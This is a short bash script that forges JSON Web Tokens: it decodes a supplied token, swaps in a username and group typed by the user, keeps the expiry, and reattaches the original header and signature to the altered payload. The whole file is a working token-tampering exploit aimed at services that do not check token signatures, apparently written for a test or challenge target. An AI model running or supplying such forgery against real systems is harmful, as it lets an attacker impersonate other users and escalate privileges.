#!/bin/bash

# Function to decode standard Base64 (for your btoa encoded tokens)
standard_base64_decode() {
  echo "$1" | base64 -d
}

# Function to encode standard Base64 (matching btoa JavaScript function)
standard_base64_encode() {
  echo -n "$1" | base64 | tr -d '\n'
}

# Ensure a token is provided as a command line argument
if [ -z "$1" ]; then
  echo "Usage: $0 <JWT_TOKEN>"
  exit 1
fi

# Get the JWT token from the command line argument
TOKEN=$1

# Split the JWT into its three parts (Header, Payload, Signature)
HEADER=$(echo $TOKEN | cut -d '.' -f 1)
PAYLOAD=$(echo $TOKEN | cut -d '.' -f 2)
SIGNATURE=$(echo $TOKEN | cut -d '.' -f 3)

# Decode the header to see the algorithm used
DECODED_HEADER=$(standard_base64_decode "$HEADER" 2>/dev/null || echo "Cannot decode header")
echo "Decoded Header: $DECODED_HEADER"

# Extract the algorithm (alg) from the decoded header if possible
if echo "$DECODED_HEADER" | grep -q "alg"; then
  ALGORITHM=$(echo $DECODED_HEADER | jq -r '.alg' 2>/dev/null || echo "Cannot parse algorithm")
  echo "Signing Algorithm: $ALGORITHM"
fi

# Decode the payload to see the user's information
DECODED_PAYLOAD=$(standard_base64_decode "$PAYLOAD" 2>/dev/null || echo "Cannot decode payload")
echo "Decoded Payload: $DECODED_PAYLOAD"

# Ask the user for new username and group
read -p "Enter new username: " NEW_USERNAME
read -p "Enter new group: " NEW_GROUP

# Modify the payload with the user input
MODIFIED_PAYLOAD=$(echo $DECODED_PAYLOAD | jq --arg username "$NEW_USERNAME" --arg group "$NEW_GROUP" \
  '. + {username: $username, group: $group}' 2>/dev/null || echo "Cannot modify payload")

# Also ensure we keep the expiration time in the token
if echo "$DECODED_PAYLOAD" | grep -q "exp"; then
  EXP_TIME=$(echo $DECODED_PAYLOAD | jq -r '.exp' 2>/dev/null)
  MODIFIED_PAYLOAD=$(echo $MODIFIED_PAYLOAD | jq --arg exp "$EXP_TIME" '.exp = ($exp | tonumber)' 2>/dev/null)
fi

echo "Modified Payload: $MODIFIED_PAYLOAD"

# Encode the modified payload to standard Base64
MODIFIED_PAYLOAD_ENCODED=$(standard_base64_encode "$MODIFIED_PAYLOAD")
echo "Encoded Payload: $MODIFIED_PAYLOAD_ENCODED"

# Create a new JWT with the original header, modified payload, and the same signature
FINAL_JWT="${HEADER}.${MODIFIED_PAYLOAD_ENCODED}.${SIGNATURE}"
echo "Final JWT: $FINAL_JWT"
